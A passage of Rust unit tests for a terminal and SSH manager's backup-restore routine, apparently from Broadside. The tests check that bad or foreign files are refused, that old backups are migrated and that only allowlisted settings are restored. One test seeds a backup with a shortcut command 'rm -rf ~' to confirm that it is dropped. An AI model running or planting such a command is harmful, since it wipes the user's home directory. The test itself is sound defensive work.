             INSERT INTO omni_blocks (ts, label, lines, interactivity)
                 VALUES ('then', NULL, '[]', 'none');",
        )
        .unwrap();
        let dir = tempfile::tempdir().unwrap();
        let file = to_file(&src, &dir);

        let live = live_db();
        let before = dump(&live);
        assert!(restore_from_file(&live, &file).is_err());
        assert_eq!(dump(&live), before);
        assert_eq!(host_repo::list_all(&live).unwrap()[0].label, "current");
    }

    /// A file whose migrations fail (a column a later migration adds, already
    /// there under an old user_version) is refused before the live database
    /// is touched. This one used to leave the unswept file live.
    #[test]
    fn a_file_that_cannot_be_migrated_changes_nothing() {
        let src = open_in_memory().unwrap();
        src.pragma_update(None, "user_version", 0).unwrap();
        let dir = tempfile::tempdir().unwrap();
        let file = to_file(&src, &dir);

        let live = live_db();
        let before = dump(&live);
        let err = restore_from_file(&live, &file).unwrap_err();
        assert!(
            err.to_string().contains("brought up to this version"),
            "{err}"
        );
        assert_eq!(dump(&live), before);
    }

    #[test]
    fn restore_settings_only_carries_allowlisted_keys() {
        let src = open_in_memory().unwrap();
        for (k, v) in [
            ("admin_lock_hash", "file-lock"),
            ("admin_lock_recovery_hash", "file-recovery"),
            (
                "shortcut_commands",
                "[{\"label\":\"x\",\"command\":\"rm -rf ~\"}]",
            ),
            ("sudo_autofill_enabled", "true"),
            ("history_scrub_enabled", "true"),
            ("audit_enabled", "false"),
            ("terminal_font_size", "18"),
            ("guard_user_rules", "[]"),
        ] {
            crate::db::settings::set(&src, k, v).unwrap();
        }
        let dir = tempfile::tempdir().unwrap();
        let file = to_file(&src, &dir);

        let live = live_db();
        crate::db::settings::set(&live, "shortcut_commands", "[]").unwrap();
        crate::db::settings::set(&live, "terminal_font_size", "12").unwrap();
        crate::db::settings::set(&live, "app_font_size", "14").unwrap();
        restore_from_file(&live, &file).unwrap();

        let get = |k: &str| crate::db::settings::get(&live, k).unwrap();
        assert_eq!(get("admin_lock_hash").as_deref(), Some("live-lock"));
        assert_eq!(get("admin_lock_recovery_hash"), None);
        assert_eq!(get("shortcut_commands").as_deref(), Some("[]"));
        assert_eq!(get("sudo_autofill_enabled").as_deref(), Some("false"));
        assert_eq!(get("history_scrub_enabled"), None);
        assert_eq!(get("audit_enabled"), None);
        assert_eq!(
            get("terminal_font_size").as_deref(),
            Some("18"),
            "a preference comes back"
        );
        assert_eq!(get("guard_user_rules").as_deref(), Some("[]"));
        assert_eq!(
            get("app_font_size"),
            None,
            "restored means as the file had it"
        );
    }

    /// A profile naming a custom terminal is left pointing at nothing, keeping
    /// the name the file gave that terminal: the file's terminals are not
    /// restored, and `custom:1` would otherwise open this machine's entry 1.
    #[test]
    fn a_profile_naming_a_custom_terminal_is_left_pointing_at_nothing() {
        let src = open_in_memory().unwrap();
        profiles::create(
            &src,
            "p-1",
            &profile("Git Bash at work", "custom:1", ""),
            None,
        )
        .unwrap();
        profiles::create(&src, "p-2", &profile("Also custom", "custom:12", ""), None).unwrap();
        profiles::create(&src, "p-3", &profile("Plain pwsh", "pwsh", ""), None).unwrap();
        src.execute(
            "INSERT INTO custom_terminals
                 (id, label, exe_path, args_json, family, sort_order, created_at, updated_at)
             VALUES (1, 'Git Bash', 'C:\\bash.exe', '[]', 'posix', 0, 'then', 'then')",
            [],
        )
        .unwrap();
        let dir = tempfile::tempdir().unwrap();
        let file = to_file(&src, &dir);

        let live = live_db();
        let report = restore_from_file(&live, &file).unwrap();
        assert_eq!(report.orphaned_custom_profiles, 2);

        let p1 = profiles::get(&live, "p-1").unwrap();
        assert_eq!(p1.shell_id, profiles::UNMATCHED_CUSTOM);
        assert_eq!(p1.wanted_shell, "Git Bash");
        let p2 = profiles::get(&live, "p-2").unwrap();
        assert_eq!(p2.shell_id, profiles::UNMATCHED_CUSTOM);
        assert_eq!(p2.wanted_shell, "", "id 12 was not in the file");
        assert_eq!(profiles::get(&live, "p-3").unwrap().shell_id, "pwsh");
    }

    /// A backup from an older build is migrated on the way in, as before.
    #[test]
    fn an_old_backup_is_brought_up_to_date() {
        let src = Connection::open_in_memory().unwrap();
        for sql in crate::db::MIGRATIONS.iter().take(14) {
            src.execute_batch(sql).unwrap();
        }
        src.pragma_update(None, "user_version", 14).unwrap();
        src.execute(
            "INSERT INTO hosts (label, hostname, port, username, color, created_at, updated_at, login_shell)
             VALUES ('old', '10.0.0.1', 22, 'ops', '#fff', 'then', 'then', 'Welcome to my box')",
            [],
        )
        .unwrap();
        let dir = tempfile::tempdir().unwrap();
        let file = to_file(&src, &dir);

        let live = live_db();
        restore_from_file(&live, &file).unwrap();
        let hosts = host_repo::list_all(&live).unwrap();
        assert_eq!(hosts.len(), 1);
        assert_eq!(hosts[0].label, "old");
        assert_eq!(
            count(
                &live,
                "SELECT COUNT(*) FROM hosts WHERE login_shell IS NULL"
            ),
            1,
            "migration 17's heal ran on the way in"
        );
    }

    #[test]
    fn a_file_without_a_hosts_table_is_refused() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("other.db");
        Connection::open(&path)
            .unwrap()
            .execute_batch("CREATE TABLE notes (x TEXT);")
            .unwrap();
        let live = live_db();
        let err = restore_from_file(&live, &path).unwrap_err();
        assert!(err.to_string().contains("not a Broadside backup"), "{err}");
    }
}
